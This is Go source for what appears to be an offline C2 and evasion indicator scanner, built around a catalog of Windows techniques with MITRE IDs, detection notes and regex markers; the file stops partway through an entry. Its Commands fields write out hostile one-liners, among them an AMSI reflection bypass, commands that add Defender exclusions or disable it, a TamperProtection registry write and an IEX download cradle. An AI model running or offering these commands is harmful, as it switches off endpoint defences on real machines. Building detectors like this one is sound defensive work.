package main

import (
	"bufio"
	"crypto/sha256"
	"encoding/hex"
	"io"
	"os"
	"path/filepath"
	"regexp"
	"sort"
	"strconv"
	"strings"
)

// ═══════════════════════════════════════════════════════════════
// detFinding → core Finding
// ═══════════════════════════════════════════════════════════════

func convert(fs []detFinding) []Finding {
	out := make([]Finding, 0, len(fs))
	for _, f := range fs {
		var attck []string
		if f.Technique != "" {
			attck = append(attck, f.Technique)
		}
		subj := f.Tactic
		if f.File != "" {
			if subj != "" {
				subj += " · "
			}
			subj += filepath.Base(f.File)
			if f.Line > 0 {
				subj += ":" + strconv.Itoa(f.Line)
			}
		}
		out = append(out, Finding{
			ID: f.RuleID, Severity: strings.ToUpper(f.Severity), Title: f.Title,
			Subject: subj, Description: f.Detail, Evidence: f.Evidence,
			ATTCK: attck, Remediation: f.Detection, Reference: firstNonEmpty(f.Refs...),
		})
	}
	return out
}

func report(op, target string, fs []detFinding, extra func(*Report)) *Report {
	sortFindings(fs)
	r := newReport(op, target)
	if extra != nil {
		extra(r)
	}
	for _, f := range convert(fs) {
		r.AddFinding(f)
	}
	if len(fs) == 0 {
		r.Note("No C2 indicators matched — clean, or the artifact is outside this tool's signature set.")
	}
	r.Note("Offline detection only — OC2 performs no network, beacon or control activity.")
	return r
}

// ═══════════════════════════════════════════════════════════════
// SCAN
// ═══════════════════════════════════════════════════════════════

func scanOne(path string) ([]detFinding, error) {
	fi, err := os.Stat(path)
	if err != nil {
		return nil, err
	}
	if fi.Size() > int64(CFG.MaxBytes) {
		f, err := os.Open(path)
		if err != nil {
			return nil, err
		}
		defer f.Close()
		return scanReader(filepath.Base(path), io.LimitReader(f, int64(CFG.MaxBytes))), nil
	}
	return scanFile(path)
}

func scanTarget(path string) (*Report, int, error) {
	fi, err := os.Stat(path)
	if err != nil {
		return nil, 0, err
	}
	var all []detFinding
	scanned := 0
	addIOC := func(src, text string) {
		ips, urls, emails, paths := extractIOCs(text)
		all = append(all, iocsToFindings(src, ips, urls, emails, paths)...)
	}
	if fi.IsDir() {
		filepath.Walk(path, func(p string, info os.FileInfo, err error) error {
			if err != nil || info.IsDir() {
				return nil
			}
			if info.Size() > int64(CFG.MaxBytes) || scanned >= 5000 {
				return nil
			}
			fs, e := scanOne(p)
			if e == nil {
				all = append(all, fs...)
				if b, err := os.ReadFile(p); err == nil && int64(len(b)) <= int64(CFG.MaxBytes) {
					addIOC(filepath.Base(p), string(b))
				}
				scanned++
			}
			return nil
		})
	} else {
		fs, e := scanOne(path)
		if e != nil {
			return nil, 0, e
		}
		all = append(all, fs...)
		if b, err := os.ReadFile(path); err == nil {
			addIOC(filepath.Base(path), string(b))
		}
		scanned = 1
	}
	all = mergeFindings(all)
	r := report("C2 Indicator Scan", path, all, func(r *Report) {
		r.AddHL("Files scanned", strconv.Itoa(scanned))
		r.Add("Signatures", strconv.Itoa(countMarkers()))
	})
	return r, scanned, nil
}

func countMarkers() int { return len(buildMarkers()) }

func scanScriptFull(path string) ([]detFinding, int, error) {
	fs, err := scanScriptWithDecode(path)
	if err != nil {
		return nil, 0, err
	}
	b, _ := os.ReadFile(path)
	text := string(b)
	of, score := obfuscationFindings(text, filepath.Base(path))
	fs = append(fs, of...)
	return fs, score, nil
}

// ===== engine (extracted from v1, stdlib-only) =====

type CatalogEntry struct {
	ID        string
	Name      string
	Category  string
	Platform  string
	Tactic    string
	Technique string
	Severity  string
	Summary   string
	Detail    string
	Commands  []string
	Markers   []string
	Detection []string
	Refs      []string
	Tags      []string
}

type detFinding struct {
	RuleID    string   `json:"ruleId"`
	Title     string   `json:"title"`
	Severity  string   `json:"severity"`
	Score     int      `json:"score"`
	Tactic    string   `json:"tactic"`
	Technique string   `json:"technique"`
	File      string   `json:"file,omitempty"`
	Line      int      `json:"line,omitempty"`
	Evidence  string   `json:"evidence,omitempty"`
	Detail    string   `json:"detail,omitempty"`
	Detection string   `json:"detection,omitempty"`
	Refs      []string `json:"refs,omitempty"`
	Fprint    string   `json:"fingerprint"`
}

var detSevRank = map[string]int{"critical": 5, "high": 4, "medium": 3, "low": 2, "info": 1}

var detSevWeight = map[string]int{"critical": 40, "high": 25, "medium": 12, "low": 5, "info": 1}

func fingerprint(parts ...string) string {
	h := sha256.Sum256([]byte(strings.Join(parts, "|")))
	return hex.EncodeToString(h[:])[:16]
}

var catalog = []CatalogEntry{
	{
		ID: "AMSI-INITFAIL", Name: "AMSI amsiInitFailed patch", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1562.001", Severity: "high",
		Summary:   "Force AMSI to fail init via reflection on amsiInitFailed.",
		Detail:    "Sets System.Management.Automation.AmsiUtils amsiInitFailed=true so ScanBuffer returns clean.",
		Commands:  []string{"[Ref].Assembly.GetType('System.Management.Automation.AmsiUtils').GetField('amsiInitFailed','NonPublic,Static').SetValue($null,$true)"},
		Markers:   []string{"amsiInitFailed", "AmsiUtils", "GetField\\(\\s*['\\\"]amsiInitFailed"},
		Detection: []string{"ScriptBlock logging captures the reflection string", "Alert on amsiInitFailed references"},
		Refs:      []string{"MITRE T1562.001"},
		Tags:      []string{"amsi", "powershell", "reflection"},
	},
	{
		ID: "AMSI-CONTEXTPATCH", Name: "AMSI AmsiScanBuffer byte patch", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1562.001", Severity: "critical",
		Summary:   "Patch AmsiScanBuffer in amsi.dll to always return AMSI_RESULT_CLEAN.",
		Detail:    "Classic in-memory patch of AmsiScanBuffer (VirtualProtect + write 0xC3 or force EAX=0).",
		Commands:  []string{"$a=[Ref].Assembly.GetTypes();... VirtualProtect ..."},
		Markers:   []string{"AmsiScanBuffer", "amsi\\.dll", "VirtualProtect.*amsi"},
		Detection: []string{"ETW Microsoft-Antimalware-Scan-Interface", "Alert on amsi.dll memory protect changes"},
		Refs:      []string{"MITRE T1562.001"},
		Tags:      []string{"amsi", "patch", "memory"},
	},
	{
		ID: "AMSI-UNHOOK", Name: "AMSI DLL unload / unhook", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1562.001", Severity: "high",
		Summary:   "Unload amsi.dll from the process or restore clean stubs.",
		Detail:    "FreeLibrary(amsi.dll) or remapping of the DLL section removes the scanning capability.",
		Commands:  []string{"[Win32]::FreeLibrary((Get-Process -Id $PID).Modules | ? {$_.ModuleName -eq 'amsi.dll'})"},
		Markers:   []string{"FreeLibrary.*amsi", "amsi\\.dll"},
		Detection: []string{"Monitor FreeLibrary of amsi.dll", "Module unload telemetry"},
		Refs:      []string{"MITRE T1562.001"},
		Tags:      []string{"amsi", "unhook"},
	},
	{
		ID: "AMSI-OBFUS", Name: "AMSI string obfuscation", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1027", Severity: "medium",
		Summary:   "Obfuscate strings so AMSI signature matches fail.",
		Detail:    "Concatenation, Base64, XOR, and string-reversal hide known-bad tokens from AMSI signatures.",
		Commands:  []string{"$a='Amsi'+'Utils'; $b=[char[]](65,109,115,105)"},
		Markers:   []string{"\\+.*Amsi", "\\[char\\[\\]\\].*65,\\s*109,\\s*115,\\s*105", "String\\.Join.*Amsi"},
		Detection: []string{"Behavioral AMSI (content after decode)", "ScriptBlock logging"},
		Refs:      []string{"MITRE T1027"},
		Tags:      []string{"amsi", "obfuscation"},
	},
	{
		ID: "AMSI-REFLECT", Name: "AMSI reflection bypass variants", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1562.001", Severity: "high",
		Summary:   "Use reflection to reach AmsiUtils private fields/methods.",
		Detail:    "Variants of the Matt Graeber technique using different type-lookup strategies.",
		Commands:  []string{"[Runtime.InteropServices.Marshal]::"},
		Markers:   []string{"Runtime\\.InteropServices\\.Marshal", "GetField\\(.*NonPublic,\\s*Static"},
		Detection: []string{"Hunt reflection into AmsiUtils", "Constrained language mode"},
		Refs:      []string{"MITRE T1562.001"},
		Tags:      []string{"amsi", "reflection"},
	},
	{
		ID: "ETW-PROVIDER", Name: "ETW provider disable", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1562.006", Severity: "high",
		Summary:   "Disable ETW providers used by AMSI/Defender.",
		Detail:    "EventWrite / EtwEventWrite patching or provider enable-bit clear to blind telemetry.",
		Commands:  []string{"ntdll!EtwEventWrite patch", "etw::disable"},
		Markers:   []string{"EtwEventWrite", "etw.*disable", "NtTraceEvent"},
		Detection: []string{"Kernel ETW still fires", "Monitor ntdll write to EtwEventWrite"},
		Refs:      []string{"MITRE T1562.006"},
		Tags:      []string{"etw", "telemetry"},
	},
	{
		ID: "ETW-TRACE", Name: "ETW TraceEvent patch", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1562.006", Severity: "high",
		Summary:   "Patch ntdll!EtwEventWrite to ret immediately.",
		Detail:    "Classic Cobalt Strike / BOFs patch EtwEventWrite with XOR EAX,EAX; RET.",
		Commands:  []string{"VirtualProtect EtwEventWrite; write 0xC3"},
		Markers:   []string{"EtwEventWrite", "VirtualProtect.*Etw"},
		Detection: []string{"Alert on VirtualProtect of ntdll pages", "Userland ETW unhooking detectors"},
		Refs:      []string{"MITRE T1562.006"},
		Tags:      []string{"etw", "patch"},
	},
	{
		ID: "ETW-MINETW", Name: "MIN_ETW / .NET ETW disable", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1562.006", Severity: "medium",
		Summary:   "Disable .NET ETW (COMPlus_ETWEnabled=0).",
		Detail:    "Environment variable COMPlus_ETWEnabled=0 or DOTNET_ETWEnabled=0 blinds .NET ETW.",
		Commands:  []string{"set COMPlus_ETWEnabled=0", "$env:COMPlus_ETWEnabled='0'"},
		Markers:   []string{"COMPlus_ETWEnabled", "DOTNET_ETWEnabled"},
		Detection: []string{"Alert on COMPlus_ETWEnabled=0", "Baseline .NET ETW"},
		Refs:      []string{"MITRE T1562.006"},
		Tags:      []string{"etw", "dotnet"},
	},
	{
		ID: "DEF-WD-EXCLUDE", Name: "Windows Defender exclusion", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1562.001", Severity: "high",
		Summary:   "Add Defender path/process/extension exclusions.",
		Detail:    "Add-MpPreference -ExclusionPath / -ExclusionProcess hides tooling from Defender.",
		Commands:  []string{"Add-MpPreference -ExclusionPath C:\\temp", "Set-MpPreference -DisableRealtimeMonitoring $true"},
		Markers:   []string{"Add-MpPreference\\s+-Exclusion", "DisableRealtimeMonitoring\\s*\\$true", "Set-MpPreference.*Disable"},
		Detection: []string{"Audit Defender preference changes (event 5007)", "Alert on ExclusionPath adds"},
		Refs:      []string{"MITRE T1562.001"},
		Tags:      []string{"defender", "exclusion"},
	},
	{
		ID: "DEF-WD-DISABLE", Name: "Disable Windows Defender", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1562.001", Severity: "critical",
		Summary:   "Stop/disable Defender service and Real-Time Protection.",
		Detail:    "Stop-Service WinDefend, tamper protection bypass attempts, Set-MpPreference disables.",
		Commands:  []string{"Stop-Service WinDefend -Force", "sc stop WinDefend"},
		Markers:   []string{"Stop-Service\\s+WinDefend", "sc\\s+(stop|config)\\s+WinDefend", "DisableAntiSpyware"},
		Detection: []string{"Tamper Protection blocks most disables", "Alert on WinDefend stop attempts"},
		Refs:      []string{"MITRE T1562.001"},
		Tags:      []string{"defender", "disable"},
	},
	{
		ID: "DEF-WD-TAMPER", Name: "Tamper Protection bypass attempts", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1562.001", Severity: "critical",
		Summary:   "Attempts to disable Defender Tamper Protection.",
		Detail:    "Registry or WMI attempts against TamperProtection keys; usually fails if TP is on.",
		Commands:  []string{"reg add HKLM\\SOFTWARE\\Microsoft\\Windows Defender\\Features /v TamperProtection"},
		Markers:   []string{"TamperProtection", "Windows Defender\\\\\\\\Features"},
		Detection: []string{"Alert any TamperProtection writes", "Keep TP enabled"},
		Refs:      []string{"MITRE T1562.001"},
		Tags:      []string{"defender", "tamper"},
	},
	{
		ID: "PS-CLM", Name: "Constrained Language Mode bypass", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1059.001", Severity: "high",
		Summary:   "Bypass PowerShell Constrained Language Mode.",
		Detail:    "Techniques to escape CLM via InstallUtil, COM, or custom runspaces.",
		Commands:  []string{"$ExecutionContext.SessionState.LanguageMode"},
		Markers:   []string{"LanguageMode", "FullLanguage", "ConstrainedLanguage"},
		Detection: []string{"Monitor LanguageMode transitions", "AppLocker/WDAC for script control"},
		Refs:      []string{"MITRE T1059.001"},
		Tags:      []string{"powershell", "clm"},
	},
	{
		ID: "PS-ENC", Name: "PowerShell encoded command", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1059.001", Severity: "medium",
		Summary:   "PowerShell -EncodedCommand / -enc payload.",
		Detail:    "UTF-16LE Base64 payload hides script content from casual inspection and some AV.",
		Commands:  []string{"powershell -enc <b64>"},
		Markers:   []string{"powershell.*-e(nc|ncodedcommand)?\\s+[A-Za-z0-9+/=]{20,}", "-EncodedCommand"},
		Detection: []string{"Decode and re-scan encoded payloads", "ScriptBlock logging"},
		Refs:      []string{"MITRE T1059.001"},
		Tags:      []string{"powershell", "encoded"},
	},
	{
		ID: "PS-DOWNLOADCRADLE", Name: "PowerShell download cradle", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1105", Severity: "high",
		Summary:   "IEX (New-Object Net.WebClient).DownloadString cradles.",
		Detail:    "Classic download-and-execute cradle used to stage second-stage scripts.",
		Commands:  []string{"IEX (New-Object Net.WebClient).DownloadString('http://...')"},
		Markers:   []string{"DownloadString", "DownloadFile", "Invoke-Expression", "IEX\\s*\\(", "Net\\.WebClient"},
		Detection: []string{"Alert on DownloadString + IEX", "Proxy/TLS inspection"},
		Refs:      []string{"MITRE T1105"},
		Tags:      []string{"powershell", "cradle"},
	},
	{
		ID: "PS-BYPASS", Name: "PowerShell -ExecutionPolicy Bypass", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1059.001", Severity: "low",
		Summary:   "ExecutionPolicy Bypass / Unrestricted flags.",
		Detail:    "Common in legit admin scripts too; weak signal but useful in combination.",
		Commands:  []string{"powershell -ExecutionPolicy Bypass -File x.ps1"},
		Markers:   []string{"-ExecutionPolicy\\s+(Bypass|Unrestricted)", "-ep\\s+bypass"},
		Detection: []string{"Combine with other PS markers", "Prefer Constrained Language"},
		Refs:      []string{"MITRE T1059.001"},
		Tags:      []string{"powershell", "policy"},
	},
	{
		ID: "PS-HIDDEN", Name: "PowerShell hidden window", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1564.003", Severity: "medium",
		Summary:   "PowerShell -WindowStyle Hidden / -w hidden.",
		Detail:    "Hides the console window to reduce user awareness.",
		Commands:  []string{"powershell -w hidden -c ..."},
		Markers:   []string{"-w(indowstyle)?\\s+hidden", "-WindowStyle\\s+Hidden"},
		Detection: []string{"Combine with -enc for higher confidence", "Parent-process correlation"},
		Refs:      []string{"MITRE T1564.003"},
		Tags:      []string{"powershell", "hidden"},
	},
	{
		ID: "UNHOOK-NTDLL", Name: "ntdll unhooking", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1562.001", Severity: "high",
		Summary:   "Restore clean ntdll to remove EDR userland hooks.",
		Detail:    "Remap ntdll from disk/KnownDlls over the hooked in-memory copy.",
		Commands:  []string{"NtMapViewOfSection KnownDlls\\ntdll.dll"},
		Markers:   []string{"KnownDlls\\\\\\\\ntdll", "ntdll\\.dll.*MapView", "unhook"},
		Detection: []string{"EDR kernel callbacks still fire", "Detect ntdll remapping"},
		Refs:      []string{"MITRE T1562.001"},
		Tags:      []string{"unhook", "edr", "ntdll"},
	},
	{
		ID: "SYSCALL-DIRECT", Name: "Direct syscalls", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1106", Severity: "high",
		Summary:   "Invoke syscalls directly to skip hooked ntdll stubs.",
		Detail:    "Hell's Gate / Halo's Gate / SysWhispers resolve SSN and issue syscall instructions.",
		Commands:  []string{"SysWhispers2 / Hell's Gate"},
		Markers:   []string{"Hell'?s?\\s*Gate", "SysWhispers", "Halo'?s?\\s*Gate", "NtAllocateVirtualMemory"},
		Detection: []string{"Kernel telemetry still sees syscalls", "Call-stack anomalies"},
		Refs:      []string{"MITRE T1106"},
		Tags:      []string{"syscall", "edr"},
	},
	{
		ID: "INJECT-CREATERT", Name: "CreateRemoteThread injection", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1055.002", Severity: "high",
		Summary:   "Classic CreateRemoteThread DLL/shellcode injection.",
		Detail:    "OpenProcess + VirtualAllocEx + WriteProcessMemory + CreateRemoteThread.",
		Commands:  []string{"CreateRemoteThread(hProc, ..., pRemote, ...)"},
		Markers:   []string{"CreateRemoteThread", "WriteProcessMemory", "VirtualAllocEx"},
		Detection: []string{"Alert on cross-process CreateRemoteThread", "Monitor WriteProcessMemory"},
		Refs:      []string{"MITRE T1055.002"},
		Tags:      []string{"injection", "thread"},
	},
	{
		ID: "INJECT-APC", Name: "QueueUserAPC injection", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1055.004", Severity: "high",
		Summary:   "APC queue injection into alertable threads.",
		Detail:    "QueueUserAPC / NtQueueApcThread delivers shellcode to a target thread.",
		Commands:  []string{"QueueUserAPC(pShellcode, hThread, 0)"},
		Markers:   []string{"QueueUserAPC", "NtQueueApcThread"},
		Detection: []string{"Alert on cross-process APC queues", "Call-stack based detection"},
		Refs:      []string{"MITRE T1055.004"},
		Tags:      []string{"injection", "apc"},
	},
	{
		ID: "INJECT-PROCESSHOLLO", Name: "Process hollowing", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1055.012", Severity: "high",
		Summary:   "Create suspended process, unmap, write payload, resume.",
		Detail:    "Classic process hollowing / RunPE technique.",
		Commands:  []string{"CreateProcess(..., CREATE_SUSPENDED); NtUnmapViewOfSection; WriteProcessMemory; ResumeThread"},
		Markers:   []string{"CREATE_SUSPENDED", "NtUnmapViewOfSection", "ZwUnmapViewOfSection"},
		Detection: []string{"Alert on suspended process + image remap", "Parent/child anomalies"},
		Refs:      []string{"MITRE T1055.012"},
		Tags:      []string{"injection", "hollowing"},
	},
	{
		ID: "INJECT-ATOMBOMB", Name: "AtomBombing / section mapping", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1055", Severity: "medium",
		Summary:   "Global atom table or section-mapping injection variants.",
		Detail:    "Less common injection via atom tables or shared sections.",
		Commands:  []string{"GlobalAddAtom / NtMapViewOfSection variants"},
		Markers:   []string{"GlobalAddAtom", "NtMapViewOfSection.*PAGE_EXECUTE"},
		Detection: []string{"Hunt uncommon injection APIs", "Memory scanner"},
		Refs:      []string{"MITRE T1055"},
		Tags:      []string{"injection"},
	},
	{
		ID: "PPID-SPOOF", Name: "Parent PID spoofing", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1134.004", Severity: "high",
		Summary:   "Spoof parent process via STARTUPINFOEX attribute list.",
		Detail:    "UpdateProcThreadAttribute(PROC_THREAD_ATTRIBUTE_PARENT_PROCESS) to appear spawned by explorer/svchost.",
		Commands:  []string{"UpdateProcThreadAttribute ... PARENT_PROCESS"},
		Markers:   []string{"PROC_THREAD_ATTRIBUTE_PARENT_PROCESS", "UpdateProcThreadAttribute", "PARENT_PROCESS"},
		Detection: []string{"Compare reported vs real parent (ETW)", "Alert mismatched parents"},
		Refs:      []string{"MITRE T1134.004"},
		Tags:      []string{"ppid", "spoof"},
	},
	{
		ID: "TOKEN-IMPERSON", Name: "Token impersonation / steal", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1134.001", Severity: "high",
		Summary:   "Duplicate and impersonate tokens for privilege.",
		Detail:    "OpenProcessToken / DuplicateTokenEx / ImpersonateLoggedOnUser / CreateProcessWithTokenW.",
		Commands:  []string{"ImpersonateLoggedOnUser / CreateProcessWithTokenW"},
		Markers:   []string{"ImpersonateLoggedOnUser", "CreateProcessWithTokenW", "DuplicateTokenEx"},
		Detection: []string{"Alert on token impersonation by non-LSASS", "Privilege use auditing"},
		Refs:      []string{"MITRE T1134.001"},
		Tags:      []string{"token", "impersonation"},
	},
	{
		ID: "UAC-BYPASS-FOD", Name: "UAC bypass fodhelper", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1548.002", Severity: "high",
		Summary:   "fodhelper.exe auto-elevate UAC bypass.",
		Detail:    "Registry hijack of ms-settings\\shell\\open\\command then spawn fodhelper.",
		Commands:  []string{"fodhelper.exe after registry hijack"},
		Markers:   []string{"fodhelper\\.exe", "ms-settings\\\\\\\\shell\\\\\\\\open\\\\\\\\command"},
		Detection: []string{"Alert fodhelper with unusual child", "Monitor that registry key"},
		Refs:      []string{"MITRE T1548.002"},
		Tags:      []string{"uac", "fodhelper"},
	},
	{
		ID: "UAC-BYPASS-EVENTVWR", Name: "UAC bypass eventvwr/mscfile", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1548.002", Severity: "high",
		Summary:   "eventvwr.exe mscfile hijack UAC bypass.",
		Detail:    "Hijack HKCU\\...\\mscfile\\shell\\open\\command then launch eventvwr.",
		Commands:  []string{"eventvwr.exe"},
		Markers:   []string{"eventvwr\\.exe", "mscfile\\\\\\\\shell\\\\\\\\open\\\\\\\\command"},
		Detection: []string{"Alert eventvwr spawning non-mmc", "Monitor mscfile key"},
		Refs:      []string{"MITRE T1548.002"},
		Tags:      []string{"uac", "eventvwr"},
	},
	{
		ID: "UAC-BYPASS-SDCLT", Name: "UAC bypass sdclt", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1548.002", Severity: "medium",
		Summary:   "sdclt.exe IsolatedCommand / App Paths bypass.",
		Detail:    "sdclt auto-elevates and can be redirected via registry.",
		Commands:  []string{"sdclt.exe /kickoffelev"},
		Markers:   []string{"sdclt\\.exe", "IsolatedCommand"},
		Detection: []string{"Alert sdclt with unusual child", "Monitor IsolatedCommand"},
		Refs:      []string{"MITRE T1548.002"},
		Tags:      []string{"uac", "sdclt"},
	},
	{
		ID: "SANDBOX-SLEEP", Name: "Long sleep / timing evasion", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1497.003", Severity: "low",
		Summary:   "Long Sleep / delay to evade sandbox time limits.",
		Detail:    "Sleep(>5min), ping loops, or WaitForSingleObject stalls.",
		Commands:  []string{"Sleep(600000)", "ping -n 300 127.0.0.1"},
		Markers:   []string{"Sleep\\(\\s*[0-9]{6,}", "Start-Sleep\\s+-s(econds)?\\s+[0-9]{3,}", "ping\\s+-n\\s+[2-9][0-9]{2}"},
		Detection: []string{"Accelerate sleeps in sandbox", "Behavioral timeout extension"},
		Refs:      []string{"MITRE T1497.003"},
		Tags:      []string{"sandbox", "sleep"},
	},
	{
		ID: "SANDBOX-USER", Name: "Username / hostname sandbox checks", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1497.001", Severity: "low",
		Summary:   "Check for sandbox usernames/hostnames and exit.",
		Detail:    "Exit if username is 'sandbox', 'virus', 'maltest', 'john', 'emily', etc.",
		Commands:  []string{"if ($env:USERNAME -match 'sandbox') { exit }"},
		Markers:   []string{"USERNAME.*(sandbox|virus|malware|maltest|john|emily|currentuser)", "ComputerName.*(sandbox|sample)"},
		Detection: []string{"Use realistic sandbox personas", "Monitor early-exit after env checks"},
		Refs:      []string{"MITRE T1497.001"},
		Tags:      []string{"sandbox", "env"},
	},
	{
		ID: "SANDBOX-MAC", Name: "MAC OUI sandbox checks", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1497.001", Severity: "low",
		Summary:   "Exit if NIC MAC matches known VM OUIs (VMware/VirtualBox).",
		Detail:    "Check for 00:0C:29, 08:00:27, 00:1C:42 etc.",
		Commands:  []string{"Get-NetAdapter | ? MacAddress -match '00-0C-29'"},
		Markers:   []string{"00[:-]0C[:-]29", "08[:-]00[:-]27", "00[:-]1C[:-]42", "00[:-]50[:-]56"},
		Detection: []string{"Spoof MAC in sandbox", "Monitor early exit after MAC check"},
		Refs:      []string{"MITRE T1497.001"},
		Tags:      []string{"sandbox", "vm"},
	},
	{
		ID: "SANDBOX-CPU", Name: "CPU / RAM sandbox checks", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1497.001", Severity: "low",
		Summary:   "Exit if CPU count < 2 or RAM < 2GB.",
		Detail:    "Simple hardware heuristics used by commodity malware.",
		Commands:  []string{"if ((Get-CimInstance Win32_ComputerSystem).NumberOfLogicalProcessors -lt 2){exit}"},
		Markers:   []string{"NumberOfLogicalProcessors\\s*-lt\\s*2", "TotalPhysicalMemory.*1G", "Win32_ComputerSystem"},
		Detection: []string{"Give sandboxes adequate resources", "Monitor hardware-gated exits"},
		Refs:      []string{"MITRE T1497.001"},
		Tags:      []string{"sandbox", "hw"},
	},
	{
		ID: "OBF-BASE64", Name: "Base64 payload layers", Category: "Evasion", Platform: "cross",
		Tactic: "Defense Evasion", Technique: "T1027", Severity: "medium",
		Summary:   "Multi-layer Base64 encoding of scripts/payloads.",
		Detail:    "Repeated [Convert]::FromBase64String / base64.b64decode layers.",
		Commands:  []string{"[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(...))"},
		Markers:   []string{"FromBase64String", "base64\\.b64decode", "\\[Convert\\]::FromBase64"},
		Detection: []string{"Recursively decode and re-scan", "Entropy of long base64 blobs"},
		Refs:      []string{"MITRE T1027"},
		Tags:      []string{"obfuscation", "base64"},
	},
	{
		ID: "OBF-XOR", Name: "XOR encode payloads", Category: "Evasion", Platform: "cross",
		Tactic: "Defense Evasion", Technique: "T1027.007", Severity: "medium",
		Summary:   "XOR-encoded shellcode or scripts.",
		Detail:    "Single-byte or multi-byte XOR loops over payload buffers.",
		Commands:  []string{"for($i=0;$i -lt $b.Length;$i++){$b[$i]=$b[$i] -bxor 0x41}"},
		Markers:   []string{"-bxor\\s+0x", "\\^ 0x[0-9a-fA-F]+", "xor.?key"},
		Detection: []string{"Detect XOR decode loops", "Entropy before/after"},
		Refs:      []string{"MITRE T1027.007"},
		Tags:      []string{"obfuscation", "xor"},
	},
	{
		ID: "OBF-STRINGSPLIT", Name: "String splitting / concatenation", Category: "Evasion", Platform: "cross",
		Tactic: "Defense Evasion", Technique: "T1027", Severity: "low",
		Summary:   "Build sensitive strings by concatenation/array join.",
		Detail:    "Hides 'AmsiUtils', 'DownloadString' etc. from static signatures.",
		Commands:  []string{"'Down'+'load'+'String'"},
		Markers:   []string{"'\\w{2,}'\\s*\\+\\s*'\\w{2,}'", "String\\.Join\\(\\s*''"},
		Detection: []string{"Normalize concatenations before matching", "AST analysis"},
		Refs:      []string{"MITRE T1027"},
		Tags:      []string{"obfuscation", "string"},
	},
	{
		ID: "OBF-INVOKE", Name: "Invoke-Expression / eval abuse", Category: "Evasion", Platform: "cross",
		Tactic: "Defense Evasion", Technique: "T1059", Severity: "medium",
		Summary:   "IEX / Invoke-Expression / eval of dynamic strings.",
		Detail:    "Dynamic evaluation hides the real payload from static scanners.",
		Commands:  []string{"IEX $decoded", "eval(atob(...))"},
		Markers:   []string{"Invoke-Expression", "\\bIEX\\b", "\\beval\\s*\\(", "Invoke-Command\\s+-ScriptBlock"},
		Detection: []string{"Log the evaluated content", "Constrain language mode"},
		Refs:      []string{"MITRE T1059"},
		Tags:      []string{"obfuscation", "iex"},
	},
	{
		ID: "CLR-UNMANAGED", Name: "Unmanaged CLR host", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1055", Severity: "high",
		Summary:   "Host CLR from unmanaged code to run .NET payloads.",
		Detail:    "CLRCreateInstance / ICLRMetaHost to load assemblies in-process without powershell.exe.",
		Commands:  []string{"CLRCreateInstance(CLSID_CLRMetaHost, ...)"},
		Markers:   []string{"CLRCreateInstance", "ICLRMetaHost", "ICorRuntimeHost"},
		Detection: []string{"Alert on CLR load into non-.NET processes", "Module load telemetry"},
		Refs:      []string{"MITRE T1055"},
		Tags:      []string{"clr", "dotnet"},
	},
	{
		ID: "COM-HIJACK", Name: "COM hijacking", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1546.015", Severity: "high",
		Summary:   "Hijack COM CLSID InprocServer32 for persistence/exec.",
		Detail:    "Replace InprocServer32 with attacker DLL under HKCU so it loads in elevated/legit hosts.",
		Commands:  []string{"reg add HKCU\\Software\\Classes\\CLSID\\{...}\\InprocServer32"},
		Markers:   []string{"InprocServer32", "Software\\\\\\\\Classes\\\\\\\\CLSID"},
		Detection: []string{"Audit COM registration changes", "Baseline CLSID paths"},
		Refs:      []string{"MITRE T1546.015"},
		Tags:      []string{"com", "hijack", "persistence"},
	},
	{
		ID: "DLL-SIDELOAD", Name: "DLL sideloading", Category: "Evasion", Platform: "windows",
		Tactic: "Defense Evasion", Technique: "T1574.002", Severity: "high",
		Summary:   "Plant a DLL next to a signed EXE that loads it.",
		Detail:    "Search-order hijack / sideloading using legitimate signed applications.",
		Commands:  []string{"copy evil.dll into app dir; run signed.exe"},
		Markers:   []string{"sideload", "DLL.?search.?order", "SetDllDirectory"},
		Detection: []string{"Monitor DLL loads from user-writable dirs", "WDAC"},
		Refs:      []string{"MITRE T1574.002"},
		Tags:      []string{"dll", "sideload"},
	},
	{
		ID: "PROCESS-GHOST", Name: "Process ghosting / herpaderping", Category: "Evasion", Platform: "windows",
